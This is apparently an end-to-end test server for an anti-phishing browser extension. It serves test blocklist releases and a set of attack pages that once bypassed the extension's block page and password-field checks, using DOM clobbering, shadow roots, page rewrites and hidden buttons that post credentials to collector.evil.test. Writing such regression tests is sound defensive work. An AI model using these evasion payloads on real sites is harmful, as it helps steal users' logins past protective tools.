// Serves the test pages for every hostname (the browser maps all hosts to 127.0.0.1),
// plus two list releases: "good" and "bad" (bad has a corrupted checksum).
import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { assembleRelease } from '../../build/lists-lib.js';
import { fingerprintAll, normalizeUrl } from '../../extension/engine/fingerprint.js';

const PORT = 8765;
const PAGES = new URL('./pages/', import.meta.url);
const sources = [{ name: 'test fixture', url: 'local', license: 'test' }];

const good = await assembleRelease({
  now: new Date('2026-01-01T00:00:00Z'),
  domains: await fingerprintAll(['listed-phish.test']),
  urls: await fingerprintAll([
    normalizeUrl(`http://www.shopee.ph:${PORT}/forms/fake.html`),
    normalizeUrl(`http://www.shopee.ph:${PORT}/forms/fake2.html`),
    normalizeUrl(`http://bighost.test:${PORT}/attack/change-address`),
  ]),
  popular: await fingerprintAll(['example.com']),
  previous: null,
  sources,
});
const bad = await assembleRelease({
  now: new Date('2026-02-01T00:00:00Z'),
  domains: await fingerprintAll(['only-in-bad.test']),
  urls: await fingerprintAll([]),
  popular: await fingerprintAll(['example.com']),
  previous: null,
  sources,
});
bad.manifest.base.files.domains.sha256 = '0'.repeat(64); // the client must reject this release
const releases = { good, bad };

// Pages that try to escape the block or the field check. Each one was a real bypass once.
const FORM = '<form method="post"><input type="password" id="p" name="password"></form>';
const away = (path) => `<script>location.href = 'http://benign.test:${PORT}${path}'</script><h1>EVIL</h1>`;
const ATTACKS = {
  // on open: cancel the block page
  'jump-204': away('/204'),
  'jump-hang': away('/hang'),
  'jump-loop': `<script>setInterval(() => { location.href = 'http://benign.test:${PORT}/204'; }, 1)</script><h1>EVIL</h1>`,
  'change-address': `<script>history.replaceState(null, '', '/other.html')</script><h1>EVIL</h1>`,
  // at the field: hide it, break the facts, or change them late
  'clobber-form': `<title>PayPal login</title><form method="post"><input type="hidden" name="getAttribute"><input type="password" id="p"></form>`,
  'clobber-title': `<title>PayPal login</title><form name="title"></form>${FORM}`,
  'clobber-query': `<title>PayPal login</title><img name="querySelector">${FORM}`,
  'closed-shadow': `<title>PayPal login</title><div id="host"></div><script>
    document.getElementById('host').attachShadow({ mode: 'closed' }).innerHTML = '<input type="password" style="width:300px;height:40px">'</script>`,
  'late-title': `<title>Welcome</title>${FORM}<script>
    document.getElementById('p').focus(); setTimeout(() => { document.title = 'PayPal login'; }, 300)</script>`,
  'late-type': `<title>PayPal login</title><input id="p" name="x1"><script>
    document.getElementById('p').addEventListener('keydown', (e) => { e.target.type = 'password'; })</script>`,
  'rewrite-page': `<title>Welcome</title><script>setTimeout(() => {
    document.open();
    document.write('<title>PayPal login</title><script>addEventListener("focusin", (e) => e.stopImmediatePropagation(), true)<\\/script>${FORM}');
    document.close();
  }, 200)</script>`,
  'written-popup': `<title>Welcome</title><button id="open" onclick="window.open('about:blank').document.write('<title>PayPal login</title><input type=password id=p>')">Open</button>`,
  'decoy-button': `<title>Members</title><form action="https://collector.evil.test/steal"><button formaction="/ok" hidden></button><input type="password" id="p"></form>`,
  'many-decoys': `<title>Members</title><form action="/ok">${Array.from({ length: 300 }, (_, i) => `<button formaction="/ok${i}" hidden></button>`).join('')}<button formaction="https://collector.evil.test/steal" hidden></button><input type="password" id="p"></form>`,
  'outside-button': `<title>Members</title><form id="f" action="/ok"><input type="password" id="p"></form><button form="f" formaction="https://collector.evil.test/steal">Go</button>`,
  'stay-dialog': `<title>PayPal login</title>${FORM}<script>addEventListener('beforeunload', (e) => { e.preventDefault(); e.returnValue = 'x'; })</script>`,
  'shop-checkout': '<title>Bloom Flowers | Checkout</title><h1>Pay with PayPal</h1><form><input id="p" name="cardnumber"></form>',
};

function send(res, status, type, body) {
  res.writeHead(status, { 'content-type': type, 'cache-control': 'no-store' });
  res.end(body);
}

http.createServer(async (req, res) => {
  const { pathname, searchParams } = new URL(req.url, 'http://localhost');
  if (pathname === '/redirect') {
    res.writeHead(302, { location: searchParams.get('to') ?? '/', 'cache-control': 'no-store' });
    return res.end();
  }
  if (pathname === '/204') return res.writeHead(204).end();
  if (pathname === '/hang') return; // never answers
  const attack = ATTACKS[pathname.replace('/attack/', '')];
  if (attack) return send(res, 200, 'text/html; charset=utf-8', `<!DOCTYPE html>${attack}`);
  const list = pathname.match(/^\/lists\/(good|bad)\/(.+)$/);
  if (list) {
    const release = releases[list[1]];
    if (list[2] === 'manifest.json') return send(res, 200, 'application/json', JSON.stringify(release.manifest));
    const file = release.files.find((f) => f.meta.file === list[2]);
    return file ? send(res, 200, 'application/octet-stream', Buffer.from(file.bytes)) : send(res, 404, 'text/plain', 'not found');
  }
  try {
    send(res, 200, 'text/html; charset=utf-8', await readFile(new URL(`.${pathname}`, PAGES)));
  } catch {
    send(res, 404, 'text/plain', 'not found');
  }
}).listen(PORT, () => console.log(`e2e server on http://127.0.0.1:${PORT}`));
